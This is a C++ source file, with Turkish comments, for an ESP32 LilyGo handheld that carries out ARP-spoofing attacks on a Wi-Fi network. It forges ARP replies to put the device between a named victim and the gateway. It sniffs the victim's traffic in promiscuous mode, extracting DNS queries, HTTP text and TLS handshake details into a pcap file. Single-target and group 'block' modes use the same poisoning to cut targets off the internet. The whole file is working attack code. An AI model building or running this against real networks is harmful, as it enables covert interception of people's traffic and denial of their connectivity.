#include "arp_mitm.h"
#include <WiFi.h>
#include <SD.h>
#include <FS.h>
#include <string.h>
#include <stdlib.h>
#include <LilyGoLib.h>
#include "esp_wifi.h"
#include "esp_private/wifi.h"


#define MITM_PCAP_MAGIC      0xa1b2c3d4
#define MITM_PCAP_VER_MAJ    2
#define MITM_PCAP_VER_MIN    4
#define MITM_PCAP_SNAPLEN    65535
#define MITM_PCAP_LINKTYPE   1    

// Donanım Koruması: Wi-Fi STA modu aktif değilse asla ham paket basma (Crash/Panic önleyici)
static inline bool is_wifi_tx_ready(void) {
    wifi_mode_t mode;
    if (esp_wifi_get_mode(&mode) != ESP_OK) return false;
    if (mode != WIFI_MODE_STA && mode != WIFI_MODE_APSTA) return false;
    return true;
}

static inline esp_err_t safe_wifi_internal_tx(wifi_interface_t ifx, void* buffer, uint16_t len) {
    if (!is_wifi_tx_ready()) return ESP_ERR_INVALID_STATE;
    return esp_wifi_internal_tx(ifx, buffer, len);
}


#define ETH_HDR_LEN      14
#define ARP_HDR_LEN      28
#define FRAME_LEN        42
#define ARP_REPLY_OP     2
#define ARP_HW_TYPE      1
#define ARP_PROTO_IP     0x0800
#define ETH_PROTO_ARP    0x0806


#define MITM_RING_COUNT  8
#define MITM_RING_MAXPKT 1500

struct MitmRingEntry {
    uint32_t ts_sec;
    uint32_t ts_usec;
    uint16_t len;
    uint8_t  data[MITM_RING_MAXPKT];
};

static MitmRingEntry      mitm_ring[MITM_RING_COUNT];
static volatile int       mitm_ring_head = 0;
static volatile int       mitm_ring_tail = 0;


static bool           mitm_active       = false;
static ArpMitmConfig  mitm_cfg;
static ArpMitmStats   mitm_stats;
static File           mitm_pcap_file;
static uint8_t        mitm_src_mac[6];
static uint32_t       mitm_start_ms     = 0;
static uint32_t       mitm_last_arp_ms  = 0;
#define MITM_ARP_INTERVAL_MS  2000


static void write_pcap_global_header(File& f) {
    uint32_t magic    = MITM_PCAP_MAGIC;
    uint16_t vmaj     = MITM_PCAP_VER_MAJ;
    uint16_t vmin     = MITM_PCAP_VER_MIN;
    int32_t  thiszone = 0;
    uint32_t sigfigs  = 0;
    uint32_t snaplen  = MITM_PCAP_SNAPLEN;
    uint32_t linktype = MITM_PCAP_LINKTYPE;

    f.write((uint8_t*)&magic,    4);
    f.write((uint8_t*)&vmaj,     2);
    f.write((uint8_t*)&vmin,     2);
    f.write((uint8_t*)&thiszone, 4);
    f.write((uint8_t*)&sigfigs,  4);
    f.write((uint8_t*)&snaplen,  4);
    f.write((uint8_t*)&linktype, 4);
}


static void build_arp_reply(uint8_t* frame,
                             const uint8_t* src_mac, const uint8_t* src_ip,
                             const uint8_t* dst_mac, const uint8_t* dst_ip) {
    
    memcpy(frame,     dst_mac, 6);  
    memcpy(frame + 6, src_mac, 6);  
    frame[12] = (ETH_PROTO_ARP >> 8) & 0xFF;
    frame[13] = ETH_PROTO_ARP & 0xFF;

    
    uint8_t* arp = frame + ETH_HDR_LEN;
    uint16_t hw  = htons(ARP_HW_TYPE);
    uint16_t pt  = htons(ARP_PROTO_IP);
    uint16_t op  = htons(ARP_REPLY_OP);
    memcpy(arp,      &hw, 2);   
    memcpy(arp + 2,  &pt, 2);   
    arp[4] = 6;                  
    arp[5] = 4;                  
    memcpy(arp + 6,  &op, 2);   
    memcpy(arp + 8,  src_mac, 6); 
    memcpy(arp + 14, src_ip,  4); 
    memcpy(arp + 18, dst_mac, 6); 
    memcpy(arp + 24, dst_ip,  4); 
}

static void detect_protocol(const uint8_t* pkt, uint16_t len,
                              char* proto_out, char* summary_out) {
    proto_out[0] = '\0';
    summary_out[0] = '\0';
    if (len < 14) return;

    
    const uint8_t* a1 = pkt;       
    const uint8_t* a2 = pkt + 6;   

    bool is_to_gw = (memcmp(a1, mitm_cfg.gateway_mac, 6) == 0);
    bool is_from_vic = (memcmp(a2, mitm_cfg.victim_mac, 6) == 0);
    bool is_to_vic = (memcmp(a1, mitm_cfg.victim_mac, 6) == 0);
    bool is_from_gw = (memcmp(a2, mitm_cfg.gateway_mac, 6) == 0);

    if (is_from_vic && is_to_gw) {
        snprintf(summary_out, 63, "Victim -> GW [%u B]", len);
        strncpy(proto_out, "DATA", 31);
    } else if (is_from_gw && is_to_vic) {
        snprintf(summary_out, 63, "GW -> Victim [%u B]", len);
        strncpy(proto_out, "DATA", 31);
    } else if (is_from_vic) {
        snprintf(summary_out, 63, "Victim -> Out [%u B]", len);
        strncpy(proto_out, "DATA", 31);
    } else if (is_to_vic) {
        snprintf(summary_out, 63, "Out -> Victim [%u B]", len);
        strncpy(proto_out, "DATA", 31);
    } else {
        snprintf(summary_out, 63, "Captured [%u B]", len);
        strncpy(proto_out, "DATA", 31);
    }

    
    uint16_t eth_type = ((uint16_t)pkt[12] << 8) | pkt[13];
    int ip_offset = ETH_HDR_LEN;

    if (eth_type == 0x0806) { 
        strncpy(proto_out, "ARP", 31);
        if (len >= ip_offset + 28) {
            const uint8_t* arp = pkt + ip_offset;
            uint16_t op = ((uint16_t)arp[6] << 8) | arp[7];
            if (op == 1) {
                snprintf(summary_out, 63, "ARP Request: Who has %u.%u.%u.%u?", arp[24], arp[25], arp[26], arp[27]);
            } else if (op == 2) {
                snprintf(summary_out, 63, "ARP Reply: %u.%u.%u.%u is at %02X:%02X:%02X...", arp[14], arp[15], arp[16], arp[17], arp[8], arp[9], arp[10]);
            }
        }
        return;
    } else if (eth_type == 0x86DD) { 
        strncpy(proto_out, "IPv6", 31);
        snprintf(summary_out, 63, "IPv6 Packet [%u B]", len);
        return;
    }

    if (eth_type != 0x0800) return; 
    if (len < ip_offset + 20) return;

    const uint8_t* ip = pkt + ip_offset;
    uint8_t proto = ip[9];
    int ip_header_len = (ip[0] & 0x0F) * 4;
    const uint8_t* payload = ip + ip_header_len;
    int payload_len = len - ip_offset - ip_header_len;
    if (payload_len < 0) return;

    if (proto == 17) { 
        if (payload_len < 8) return;
        uint16_t dst_port = ((uint16_t)payload[2] << 8) | payload[3];
        uint16_t src_port = ((uint16_t)payload[0] << 8) | payload[1];
        if (dst_port == 53) {
            strncpy(proto_out, "DNS", 31);
            const uint8_t* udp_payload = payload + 8;
            int udp_payload_len = payload_len - 8;
            if (udp_payload_len > 12) {
                
                const uint8_t* qname = udp_payload + 12;
                char name[48] = "";
                int ni = 0;
                while (ni < udp_payload_len - 12 - 4 && qname[ni] && ni < 40) {
                    uint8_t label_len = qname[ni++];
                    if (label_len == 0 || label_len > 63) break;
                    if (ni > 0 && name[0]) name[strlen(name)] = '.';
                    for (int j = 0; j < label_len && ni < 40; j++, ni++) {
                        char c[2] = {(char)qname[ni], 0};
                        strncat(name, c, sizeof(name) - strlen(name) - 1);
                    }
                }
                snprintf(summary_out, 63, "DNS: %s", name);
            }
        } else {
            snprintf(proto_out, 31, "UDP");
            snprintf(summary_out, 63, "UDP: %d -> %d [%d B]", src_port, dst_port, payload_len);
        }
    } else if (proto == 6) { 
        if (payload_len < 20) return;
        uint16_t dst_port = ((uint16_t)payload[2] << 8) | payload[3];
        uint16_t src_port = ((uint16_t)payload[0] << 8) | payload[1];
        uint8_t tcp_hlen = (payload[12] >> 4) * 4;
        const uint8_t* tcp_payload = payload + tcp_hlen;
        int tcp_plen = payload_len - tcp_hlen;

        if (dst_port == 443 || src_port == 443) {
            strncpy(proto_out, "TLS", 31);
            if (tcp_plen > 5 && tcp_payload[0] == 0x16) {
                snprintf(summary_out, 63, "TLS Handshake: type %02X", tcp_payload[5]);
            } else {
                snprintf(summary_out, 63, "TLS: %d -> %d [%d B]", src_port, dst_port, tcp_plen);
            }
        } else if (dst_port == 80 || src_port == 80) {
            strncpy(proto_out, "HTTP", 31);
            if (tcp_plen > 4) {
                char preview[48];
                int copy_len = tcp_plen < 40 ? tcp_plen : 40;
                memcpy(preview, tcp_payload, copy_len);
                preview[copy_len] = '\0';
                
                for (int i = 0; i < copy_len; i++) {
                    if (preview[i] < 32 || preview[i] > 126) preview[i] = '.';
                }
                snprintf(summary_out, 63, "HTTP: %s", preview);
            } else {
                snprintf(summary_out, 63, "HTTP: %d -> %d [%d B]", src_port, dst_port, tcp_plen);
            }
        } else {
            snprintf(proto_out, 31, "TCP");
            snprintf(summary_out, 63, "TCP: %d -> %d [%d B]", src_port, dst_port, payload_len);
        }
    } else if (proto == 1) { 
        strncpy(proto_out, "ICMP", 31);
        snprintf(summary_out, 63, "ICMP Packet [%d B]", payload_len);
    }
}


static volatile uint32_t mitm_pkt_seen = 0;

static void IRAM_ATTR mitm_promisc_cb(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (!mitm_active) return;
    if (type != WIFI_PKT_DATA) return;

    const wifi_promiscuous_pkt_t* pkt = (const wifi_promiscuous_pkt_t*)buf;
    uint16_t pkt_len = pkt->rx_ctrl.sig_len;
    if (pkt_len < 24 || pkt_len > MITM_RING_MAXPKT) return;

    mitm_pkt_seen++;

    const uint8_t* payload = pkt->payload;
    uint8_t fc_flags = payload[1];
    bool to_ds = fc_flags & 0x01;
    bool from_ds = fc_flags & 0x02;

    const uint8_t* a1 = payload + 4;
    const uint8_t* a2 = payload + 10;
    const uint8_t* a3 = payload + 16;

    const uint8_t* src_mac = nullptr;
    const uint8_t* dst_mac = nullptr;

    if (to_ds && !from_ds) {
        dst_mac = a3;
        src_mac = a2;
    } else if (!to_ds && from_ds) {
        dst_mac = a1;
        src_mac = a3;
    } else if (!to_ds && !from_ds) {
        dst_mac = a1;
        src_mac = a2;
    } else {
        dst_mac = a3;
        src_mac = (pkt_len >= 30) ? (payload + 24) : a2;
    }

    
    bool match =
        memcmp(src_mac, mitm_cfg.victim_mac,  6) == 0 ||
        memcmp(dst_mac, mitm_cfg.victim_mac,  6) == 0 ||
        memcmp(src_mac, mitm_cfg.gateway_mac, 6) == 0 ||
        memcmp(dst_mac, mitm_cfg.gateway_mac, 6) == 0;

    if (!match) return;

    
    uint8_t fc_subtype = (payload[0] >> 4) & 0x0F;
    
    
    if ((fc_subtype >= 4 && fc_subtype <= 7) || fc_subtype >= 12) return;

    int mac_header_len = 24; 
    if (to_ds && from_ds) {
        mac_header_len += 6; 
    }
    if ((fc_subtype & 0x08) != 0) {
        mac_header_len += 2; 
    }
    if (fc_flags & 0x80) {
        mac_header_len += 4; 
    }

    bool protected_frame = fc_flags & 0x40;
    int llc_offset = mac_header_len + (protected_frame ? 8 : 0);
    uint16_t eth_type = 0; 
    int ip_payload_offset = 0;

    if (pkt_len >= llc_offset + 8) {
        
        if (payload[llc_offset] == 0xAA && 
            payload[llc_offset + 1] == 0xAA &&
            payload[llc_offset + 2] == 0x03 &&
            payload[llc_offset + 3] == 0x00 &&
            payload[llc_offset + 4] == 0x00 &&
            payload[llc_offset + 5] == 0x00) {
            
            eth_type = ((uint16_t)payload[llc_offset + 6] << 8) | payload[llc_offset + 7];
            ip_payload_offset = llc_offset + 8;
        }
    }

    
    if (eth_type == 0) return;

    int ip_len = pkt_len - ip_payload_offset;
    if (ip_len <= 0 || ip_len > (MITM_RING_MAXPKT - 14)) return;

    
    if (eth_type == 0x0800 && ip_len >= 20) { 
        uint16_t ip_total_len = ((uint16_t)payload[ip_payload_offset + 2] << 8) | payload[ip_payload_offset + 3];
        if (ip_total_len >= 20 && ip_total_len <= ip_len) {
            ip_len = ip_total_len;
        }
    } else if (eth_type == 0x86DD && ip_len >= 40) { 
        uint16_t ipv6_payload_len = ((uint16_t)payload[ip_payload_offset + 4] << 8) | payload[ip_payload_offset + 5];
        uint32_t ipv6_total_len = 40 + ipv6_payload_len;
        if (ipv6_total_len <= (uint32_t)ip_len) {
            ip_len = ipv6_total_len;
        }
    } else if (eth_type == 0x0806) { 
        if (ip_len >= 28) {
            ip_len = 28;
        }
    }

    int next_head = (mitm_ring_head + 1) % MITM_RING_COUNT;
    if (next_head == mitm_ring_tail) return; 

    MitmRingEntry& entry = mitm_ring[mitm_ring_head];
    uint32_t now_ms = millis();
    entry.ts_sec  = now_ms / 1000;
    entry.ts_usec = (now_ms % 1000) * 1000;
    entry.len     = 14 + ip_len;

    
    memcpy(entry.data, dst_mac, 6);
    memcpy(entry.data + 6, src_mac, 6);
    entry.data[12] = (eth_type >> 8) & 0xFF;
    entry.data[13] = eth_type & 0xFF;

    
    memcpy(entry.data + 14, payload + ip_payload_offset, ip_len);

    mitm_ring_head = next_head;
}


void arp_mitm_start(const ArpMitmConfig& cfg) {
    if (mitm_active) arp_mitm_stop();

    memcpy(&mitm_cfg, &cfg, sizeof(mitm_cfg));
    memset(&mitm_stats, 0, sizeof(mitm_stats));
    strncpy(mitm_stats.save_path, cfg.save_path, sizeof(mitm_stats.save_path) - 1);

    WiFi.macAddress(mitm_src_mac);

    
    instance.lockSPI(portMAX_DELAY);
    if (SD.begin()) {
        if (!SD.exists("/arplog")) SD.mkdir("/arplog");
        mitm_pcap_file = SD.open(cfg.save_path, FILE_WRITE);
        if (mitm_pcap_file) {
            write_pcap_global_header(mitm_pcap_file);
        }
    }
    instance.unlockSPI();

    mitm_ring_head = 0;
    mitm_ring_tail = 0;
    mitm_start_ms  = millis();
    mitm_last_arp_ms = 0;
    mitm_active    = true;

    
    esp_wifi_set_promiscuous(true);
    wifi_promiscuous_filter_t filter = {.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL};
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(mitm_promisc_cb);

    Serial.printf("[MITM] Started. Victim: %d.%d.%d.%d, GW: %d.%d.%d.%d\n",
        cfg.victim_ip[0], cfg.victim_ip[1], cfg.victim_ip[2], cfg.victim_ip[3],
        cfg.gateway_ip[0], cfg.gateway_ip[1], cfg.gateway_ip[2], cfg.gateway_ip[3]);
}

void arp_mitm_stop(void) {
    if (!mitm_active) return;
    mitm_active = false;

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);

    instance.lockSPI(portMAX_DELAY);
    if (mitm_pcap_file) {
        mitm_pcap_file.flush();
        mitm_pcap_file.close();
    }
    instance.unlockSPI();
    Serial.printf("[MITM] Stopped. %lu packets, %lu bytes\n",
        mitm_stats.packets_captured, mitm_stats.bytes_captured);
}

bool arp_mitm_is_active(void) { return mitm_active; }

void arp_mitm_get_stats(ArpMitmStats* out) {
    if (!out) return;
    memcpy(out, &mitm_stats, sizeof(mitm_stats));
}

// Forward declaration
void arp_block_loop_internal(void);
static void grp_block_loop_internal(void);

void arp_mitm_loop(void) {
    arp_block_loop_internal();      // Tekil block modu tick'i
    grp_block_loop_internal();      // Grup block modu tick'i
    if (!mitm_active) return;
    if (!is_wifi_tx_ready()) return;

    uint32_t now = millis();

    if (now - mitm_last_arp_ms >= MITM_ARP_INTERVAL_MS) {
        mitm_last_arp_ms = now;

        uint8_t frame[FRAME_LEN];

        build_arp_reply(frame,
                        mitm_src_mac,       mitm_cfg.gateway_ip,
                        mitm_cfg.victim_mac, mitm_cfg.victim_ip);
        safe_wifi_internal_tx(WIFI_IF_STA, frame, FRAME_LEN);

        build_arp_reply(frame,
                        mitm_src_mac,        mitm_cfg.victim_ip,
                        mitm_cfg.gateway_mac, mitm_cfg.gateway_ip);
        safe_wifi_internal_tx(WIFI_IF_STA, frame, FRAME_LEN);

        mitm_stats.arp_sends++;
    }

    int drained = 0;
    if (mitm_ring_tail != mitm_ring_head) {
        instance.lockSPI(portMAX_DELAY);
        while (mitm_ring_tail != mitm_ring_head && drained < 4) {
            MitmRingEntry& entry = mitm_ring[mitm_ring_tail];
            mitm_ring_tail = (mitm_ring_tail + 1) % MITM_RING_COUNT;

            if (mitm_pcap_file) {
                uint32_t incl_len = entry.len;
                uint32_t orig_len = entry.len;
                mitm_pcap_file.write((uint8_t*)&entry.ts_sec,  4);
                mitm_pcap_file.write((uint8_t*)&entry.ts_usec, 4);
                mitm_pcap_file.write((uint8_t*)&incl_len,      4);
                mitm_pcap_file.write((uint8_t*)&orig_len,      4);
                mitm_pcap_file.write(entry.data, entry.len);
            }

            mitm_stats.packets_captured++;
            mitm_stats.bytes_captured += entry.len;

            detect_protocol(entry.data, entry.len,
                            mitm_stats.last_proto,
                            mitm_stats.last_summary);
            drained++;
        }
        instance.unlockSPI();
    }

    static uint32_t last_flush_pkt = 0;
    if (mitm_stats.packets_captured - last_flush_pkt >= 20) {
        last_flush_pkt = mitm_stats.packets_captured;
        instance.lockSPI(portMAX_DELAY);
        if (mitm_pcap_file) mitm_pcap_file.flush();
        instance.unlockSPI();
    }

    mitm_stats.elapsed_sec = (millis() - mitm_start_ms) / 1000;

    static uint32_t last_dbg_ms = 0;
    if (millis() - last_dbg_ms >= 5000) {
        last_dbg_ms = millis();
        Serial.printf("[MITM] Seen:%lu Captured:%lu ARPs:%lu\n",
            mitm_pkt_seen, mitm_stats.packets_captured, mitm_stats.arp_sends);
    }
}

// ─────────────────────────────────────────────────────────────────────────────
// BLOCK MODU — ARP zehirleme + paket drop (internet kesilir, iletilmez)
// ─────────────────────────────────────────────────────────────────────────────

static bool           block_active      = false;
static ArpMitmConfig  block_cfg;
static uint32_t       block_last_arp_ms = 0;
#define BLOCK_ARP_INTERVAL_MS  1500

void arp_block_start(const ArpMitmConfig& cfg) {
    if (mitm_active) arp_mitm_stop();  // MITM aktifse önce durdur
    if (block_active) arp_block_stop();

    memcpy(&block_cfg, &cfg, sizeof(block_cfg));

    // WiFi STA aktif değilse restore et (STOP MITM sonrası OFF olabilir)
    wifi_mode_t cur_mode;
    esp_wifi_get_mode(&cur_mode);
    if (cur_mode == WIFI_MODE_NULL || cur_mode == WIFI_MODE_AP) {
        WiFi.mode(WIFI_STA);
        delay(150);
    }

    WiFi.macAddress(mitm_src_mac);

    block_last_arp_ms = 0;
    block_active = true;

    Serial.printf("[BLOCK] Started. Victim: %d.%d.%d.%d\n",
        cfg.victim_ip[0], cfg.victim_ip[1], cfg.victim_ip[2], cfg.victim_ip[3]);
}

void arp_block_stop(void) {
    if (!block_active) return;
    block_active = false;
    arp_block_restore();
    Serial.println("[BLOCK] Stopped. Restoring ARP cache...");
}

bool arp_block_is_active(void) { return block_active; }

void arp_block_restore(void) {
    if (!is_wifi_tx_ready()) return;
    uint8_t frame[FRAME_LEN];
    for (int i = 0; i < 5; i++) {
        // Gateway'e: "Hedefin gerçek MAC'i bu"
        build_arp_reply(frame,
                        block_cfg.victim_mac,  block_cfg.victim_ip,
                        block_cfg.gateway_mac, block_cfg.gateway_ip);
        safe_wifi_internal_tx(WIFI_IF_STA, frame, FRAME_LEN);

        // Hedefe: "Gateway'in gerçek MAC'i bu"
        build_arp_reply(frame,
                        block_cfg.gateway_mac, block_cfg.gateway_ip,
                        block_cfg.victim_mac,  block_cfg.victim_ip);
        safe_wifi_internal_tx(WIFI_IF_STA, frame, FRAME_LEN);

        delay(80);
    }
    Serial.println("[BLOCK] ARP restore complete.");
}

// Block loop — arp_mitm_loop() içinden çağrılır
void arp_block_loop_internal(void) {
    if (!block_active) return;
    if (!is_wifi_tx_ready()) return;
    uint32_t now = millis();
    if (now - block_last_arp_ms >= BLOCK_ARP_INTERVAL_MS) {
        block_last_arp_ms = now;
        uint8_t frame[FRAME_LEN];

        // Hedefe sürekli "Ben gateway'im" de → hedef internete çıkamaz
        build_arp_reply(frame,
                        mitm_src_mac,        block_cfg.gateway_ip,
                        block_cfg.victim_mac, block_cfg.victim_ip);
        safe_wifi_internal_tx(WIFI_IF_STA, frame, FRAME_LEN);

        // Gateway'e sürekli "Ben hedefim" de → internetten gelen paket kaybolur
        build_arp_reply(frame,
                        mitm_src_mac,         block_cfg.victim_ip,
                        block_cfg.gateway_mac, block_cfg.gateway_ip);
        safe_wifi_internal_tx(WIFI_IF_STA, frame, FRAME_LEN);
    }
}


// ─────────────────────────────────────────────────────────────────────────────
// GROUP BLOCK MODU — Birden fazla hedefin internet bağlantısını kes
// ─────────────────────────────────────────────────────────────────────────────

#define GRP_BLOCK_PERIOD_MS  1500
#define GRP_BLOCK_STEP_MS    8

static bool           grp_block_active  = false;
static ArpBlockTarget grp_targets[BLOCK_GRP_MAX];
static int            grp_target_count  = 0;
static uint8_t        grp_gw_ip[4];
static uint8_t        grp_gw_mac[6];
static uint32_t       grp_last_arp_ms   = 0;
static uint32_t       grp_tx_count      = 0;

void arp_block_grp_start(const ArpBlockTarget* targets, int count,
                          const uint8_t* gateway_ip, const uint8_t* gateway_mac) {
    if (block_active)     arp_block_stop();
    if (mitm_active)      arp_mitm_stop();
    if (grp_block_active) arp_block_grp_stop();

    if (count <= 0 || count > BLOCK_GRP_MAX) return;

    wifi_mode_t cur_mode;
    esp_wifi_get_mode(&cur_mode);
    if (cur_mode == WIFI_MODE_NULL || cur_mode == WIFI_MODE_AP) {
        WiFi.mode(WIFI_STA);
        delay(150);
    }

    WiFi.macAddress(mitm_src_mac);
    memcpy(grp_targets, targets, count * sizeof(ArpBlockTarget));
    grp_target_count = count;
    memcpy(grp_gw_ip,  gateway_ip,  4);
    memcpy(grp_gw_mac, gateway_mac, 6);

    grp_last_arp_ms  = 0;
    grp_tx_count     = 0;
    grp_block_active = true;

    Serial.printf("[GRP BLOCK] Started: %d Targets\n", count);
    for (int i = 0; i < count; i++) {
        Serial.printf("[GRP BLOCK]   -> %d.%d.%d.%d  [%02X:%02X:%02X:%02X:%02X:%02X]\n",
            grp_targets[i].victim_ip[0], grp_targets[i].victim_ip[1],
            grp_targets[i].victim_ip[2], grp_targets[i].victim_ip[3],
            grp_targets[i].victim_mac[0], grp_targets[i].victim_mac[1],
            grp_targets[i].victim_mac[2], grp_targets[i].victim_mac[3],
            grp_targets[i].victim_mac[4], grp_targets[i].victim_mac[5]);
    }
    Serial.printf("[GRP BLOCK] TX loop active (%dms period, %dms step)\n",
                  GRP_BLOCK_PERIOD_MS, GRP_BLOCK_STEP_MS);
}

void arp_block_grp_stop(void) {
    if (!grp_block_active) return;
    grp_block_active = false;

    Serial.printf("[GRP BLOCK] Stopped. Total TX: %lu\n", (unsigned long)grp_tx_count);
    Serial.printf("[RESTORE] Restoring ARP cache for %d targets...\n", grp_target_count);

    if (is_wifi_tx_ready()) {
        uint8_t frame[FRAME_LEN];
        for (int i = 0; i < grp_target_count; i++) {
            for (int r = 0; r < 3; r++) {
                // Gateway'e: "Hedefin gerçek MAC'i bu"
                build_arp_reply(frame,
                                grp_targets[i].victim_mac, grp_targets[i].victim_ip,
                                grp_gw_mac,                grp_gw_ip);
                safe_wifi_internal_tx(WIFI_IF_STA, frame, FRAME_LEN);

                // Hedefe: "Gateway'in gerçek MAC'i bu"
                build_arp_reply(frame,
                                grp_gw_mac, grp_gw_ip,
                                grp_targets[i].victim_mac, grp_targets[i].victim_ip);
                safe_wifi_internal_tx(WIFI_IF_STA, frame, FRAME_LEN);

                delay(30);
            }
            Serial.printf("[RESTORE] %d.%d.%d.%d OK\n",
                grp_targets[i].victim_ip[0], grp_targets[i].victim_ip[1],
                grp_targets[i].victim_ip[2], grp_targets[i].victim_ip[3]);
        }
        Serial.println("[RESTORE] Network healed successfully.");
    }
    grp_target_count = 0;
}

bool     arp_block_grp_is_active(void) { return grp_block_active; }
int      arp_block_grp_count(void)     { return grp_target_count; }
uint32_t arp_block_grp_tx_count(void)  { return grp_tx_count; }

// arp_mitm_loop() içinden çağrılır
static void grp_block_loop_internal(void) {
    if (!grp_block_active || grp_target_count == 0) return;
    if (!is_wifi_tx_ready()) return;

    uint32_t now = millis();
    if (now - grp_last_arp_ms < GRP_BLOCK_PERIOD_MS) return;
    grp_last_arp_ms = now;

    uint8_t frame[FRAME_LEN];
    for (int i = 0; i < grp_target_count; i++) {
        // Hedefe: "Ben gateway'im" → hedef internete çıkamaz
        build_arp_reply(frame,
                        mitm_src_mac,              grp_gw_ip,
                        grp_targets[i].victim_mac, grp_targets[i].victim_ip);
        safe_wifi_internal_tx(WIFI_IF_STA, frame, FRAME_LEN);

        // Gateway'e: "Ben hedefim" → internetten gelen paket kaybolur
        build_arp_reply(frame,
                        mitm_src_mac, grp_targets[i].victim_ip,
                        grp_gw_mac,   grp_gw_ip);
        safe_wifi_internal_tx(WIFI_IF_STA, frame, FRAME_LEN);

        grp_tx_count++;

        if (i < grp_target_count - 1) {
            delay(GRP_BLOCK_STEP_MS);
        }
    }
}
